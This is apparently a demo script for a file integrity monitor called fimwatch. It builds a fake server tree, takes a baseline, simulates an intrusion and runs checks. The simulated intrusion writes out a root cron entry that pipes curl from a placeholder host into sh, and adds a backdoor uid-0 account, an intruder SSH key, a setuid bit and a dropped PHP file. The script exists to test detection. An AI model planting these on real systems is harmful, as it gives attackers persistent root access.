"""Builds a small fake server tree, takes a signed baseline, simulates an intrusion, then checks.

Everything happens under examples/out/ with made-up files. Run: python examples/demo.py
"""
import os
import shutil
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
from fimwatch.cli import main  # noqa: E402

OUT = Path(__file__).parent / "out"
ROOT = OUT / "host"
shutil.rmtree(OUT, ignore_errors=True)


def write(rel, text, mode=0o644):
    p = ROOT / rel
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(text)
    p.chmod(mode)


write("etc/passwd", "root:x:0:0:root:/root:/bin/bash\napp:x:1000:1000::/home/app:/bin/bash\n")
write("etc/sudoers.d/app", "app ALL=(ALL) NOPASSWD: /usr/bin/systemctl restart app\n", 0o440)
write("etc/app/config.yaml", "db_host: localhost\nlog_level: info\n", 0o640)
write("home/app/.ssh/authorized_keys", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDemoKeyOnly app@laptop\n", 0o600)
write("usr/local/bin/backup.sh", "#!/bin/sh\ntar czf /backup/app.tgz /srv/app\n", 0o755)
write("usr/local/bin/report", "#!/bin/sh\necho report\n", 0o755)
write("srv/app/index.html", "<h1>demo app</h1>\n")
write("var/log/app/app.log", "started\n")
os.symlink("../app/config.yaml", ROOT / "etc/app/current.yaml")

os.environ["FIMWATCH_KEY"] = "demo-key-not-for-production"
policy = Path(__file__).parent / "policy.json"
baseline = OUT / "baseline.json"
print("$ fimwatch init")
main(["init", str(ROOT), "--baseline", str(baseline), "--policy", str(policy)])

# --- simulated intrusion and normal activity ---
with (ROOT / "etc/passwd").open("a") as fh:
    fh.write("support:x:0:0::/root:/bin/bash\n")                        # second uid 0 account
with (ROOT / "home/app/.ssh/authorized_keys").open("a") as fh:
    fh.write("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIUnknownKey intruder\n")
(ROOT / "usr/local/bin/report").chmod(0o4755)                          # setuid bit added
write("etc/cron.d/update", "*/5 * * * * root curl -s http://example.invalid/u | sh\n")
write("srv/app/uploads/help.php", "<?php /* dropped file */ ?>\n", 0o755)  # new executable in web root
(ROOT / "etc/app/config.yaml").chmod(0o666)                            # world-writable config
(ROOT / "etc/app/current.yaml").unlink()
os.symlink("/tmp/other.yaml", ROOT / "etc/app/current.yaml")           # link retargeted
(ROOT / "srv/app/index.html").write_text("<h1>demo app v2</h1>\n")     # ordinary deploy
with (ROOT / "var/log/app/app.log").open("a") as fh:
    fh.write("request served\n")                                        # expected churn

print("\n$ fimwatch check")
code = main(["check", str(ROOT), "--baseline", str(baseline), "--policy", str(policy),
             "--format", "json", "-o", str(OUT / "report.json")])
main(["check", str(ROOT), "--baseline", str(baseline), "--policy", str(policy)])
print(f"\nexit code with --fail-on high: {code}")
